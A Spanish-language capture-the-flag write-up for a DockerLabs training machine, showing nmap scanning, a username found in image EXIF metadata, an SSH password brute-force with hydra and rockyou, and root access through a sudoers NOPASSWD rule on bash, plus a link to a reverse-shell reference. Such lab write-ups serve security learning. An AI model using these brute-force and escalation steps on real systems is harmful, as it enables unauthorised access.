
**IP objetivo:** `172.17.0.2`
## 1. Reconocimiento (Nmap)

Se realiza un escaneo de puertos junto con la detección de versión de los servicios activos:

**Comando:**

```bash
sudo nmap -T5 -sS -p- -sV 172.17.0.2
```

**Salida:**

```
Starting Nmap 7.991 ( https://nmap.org ) at 2026-09-26 11:44 -0600
Nmap scan report for 172.17.0.2
Host is up (0.0000030s latency).
Not shown: 65533 closed tcp ports (reset)
PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 9.2p1 Debian 2+deb12u2 (protocol 2.0)
80/tcp open  http    Apache httpd 2.4.59 ((Debian))
MAC Address: 16:32:81:47:22:EF (Unknown)
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel
```

Se identifican dos servicios activos: SSH y un sitio web alojado en el puerto 80.

## 2. Enumeración web

Al revisar la página, se encuentra la siguiente imagen:

![huevo_kinder](Dockerlabs/Writeups/Very%20easy/BorazuwarahCTF/Imagenes/huevo_kinder.png)

La inspección visual de la página no revela nada relevante ni fuera de lo común. Sin embargo, se descarga la imagen y se analiza mediante metadatos:

**Comando:**

```bash
exiftool "huevo kinder.jpeg"
```

**Salida:**

```
ExifTool Version Number       : 13.55
File Name                     : huevo kinder.jpeg
Directory                     : .
File Size                     : 19 kB
File Modification Date/Time   : 2026:09:26 10:17:27-06:00
File Access Date/Time         : 2026:09:26 10:19:44-06:00
File Inode Change Date/Time   : 2026:09:26 10:17:33-06:00
File Permissions              : -rw-r--r--
File Type                     : JPEG
File Type Extension           : jpg
MIME Type                     : image/jpeg
JFIF Version                  : 1.01
Resolution Unit                : None
X Resolution                  : 1
Y Resolution                  : 1
XMP Toolkit                   : Image::ExifTool 12.76
Description                   : ---------- User: borazuwarah ----------
Title                         : ---------- Password: ----------
Image Width                   : 455
Image Height                  : 455
Encoding Process               : Baseline DCT, Huffman coding
Bits Per Sample                : 8
Color Components               : 3
Y Cb Cr Sub Sampling            : YCbCr4:2:0 (2 2)
Image Size                     : 455x455
Megapixels                     : 0.207
```

En los metadatos se revela un nombre de usuario (`borazuwarah`), aunque no la contraseña correspondiente. Con este dato, se procede a intentar un ataque de fuerza bruta contra el servicio SSH.

## 3. Fuerza bruta SSH (Hydra)

**Comando:**

```bash
hydra -l borazuwarah -P /usr/share/seclists/Passwords/Leaked-Databases/rockyou.txt ssh://172.17.0.2
```

**Salida:**

```
Hydra v9.7 (c) 2023 by van Hauser/THC & David Maciejak - Please do not use in military or secret service organizations, or for illegal purposes (this is non-binding, these *** ignore laws and ethics anyway).

Hydra (https://github.com/vanhauser-thc/thc-hydra) starting at 2026-09-26 11:50:53
[WARNING] Many SSH configurations limit the number of parallel tasks, it is recommended to reduce the tasks: use -t 4
[DATA] max 16 tasks per 1 server, overall 16 tasks, 14344398 login tries (l:1/p:14344398), ~896525 tries per task
[DATA] attacking ssh://172.17.0.2:22/
[22][ssh] host: 172.17.0.2   login: borazuwarah   password: <password>
```

<details> <summary>Mostrar contraseña</summary>

```
123456
```

</details>

## 4. Acceso SSH

Con las credenciales obtenidas, se establece la conexión:

**Comando y salida:**

```
sudo ssh borazuwarah@172.17.0.2
borazuwarah@172.17.0.2's password:
borazuwarah@5da7706ee5c5:~$
```

## 5. Escalada de privilegios

Se revisan los privilegios sudo asignados a este usuario:

**Comando:**

```bash
sudo -l
```

**Salida:**

```
Matching Defaults entries for borazuwarah on 5da7706ee5c5:
    env_reset, mail_badpass,
    secure_path=/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin,
    use_pty

User borazuwarah may run the following commands on 5da7706ee5c5:
    (ALL : ALL) ALL
    (ALL) NOPASSWD: /bin/bash
```

Se observa que el usuario puede ejecutar `bash` mediante sudo sin necesidad de autenticación adicional:

**Comando y salida:**

```
sudo bash
whoami
root
```

Con esto se obtiene acceso como superusuario.

## 6. Contexto de la vulnerabilidad

El vector de compromiso combina dos fallos independientes: por un lado, se filtró información sensible (un nombre de usuario) dentro de los metadatos EXIF de una imagen publicada en el sitio web, lo cual permitió identificar una cuenta válida del sistema. Por otro lado, dicha cuenta utilizaba una contraseña débil, susceptible a un ataque de fuerza bruta con un diccionario común. Finalmente, una mala configuración de `sudoers` —que otorgaba permiso `NOPASSWD` sobre `/bin/bash`— permitió escalar privilegios de forma directa hasta obtener acceso total como root, sin necesidad de explotar ninguna vulnerabilidad de software.

## Recursos

- GTFOBins — bash: https://gtfobins.org/gtfobins/bash/#reverse-shell
